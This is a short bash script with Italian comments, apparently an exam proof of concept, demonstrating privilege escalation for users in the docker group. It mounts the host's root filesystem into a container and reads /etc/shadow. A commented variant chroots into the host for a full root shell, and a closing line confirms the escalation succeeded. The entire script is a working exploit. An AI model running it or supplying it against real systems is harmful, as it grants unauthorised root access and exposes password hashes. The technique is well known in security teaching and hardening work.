#!/bin/bash
# Es: usa docker per fare privilege escalation.
# Chi e' nel gruppo 'docker' e' root-equivalent: monta la root dell'host in un container
# e la modifica da root. PoC d'esame: qui leggiamo /etc/shadow dell'host.
set -euo pipefail
IMG="${1:-alpine}"

docker run --rm -v /:/host "$IMG" cat /host/etc/shadow | head -n 5

# Variante interattiva (chroot completo come root sull'host):
#   docker run --rm -it -v /:/host "$IMG" chroot /host sh
echo "[+] Letto /etc/shadow dell'host tramite container -> privesc via gruppo docker confermato."
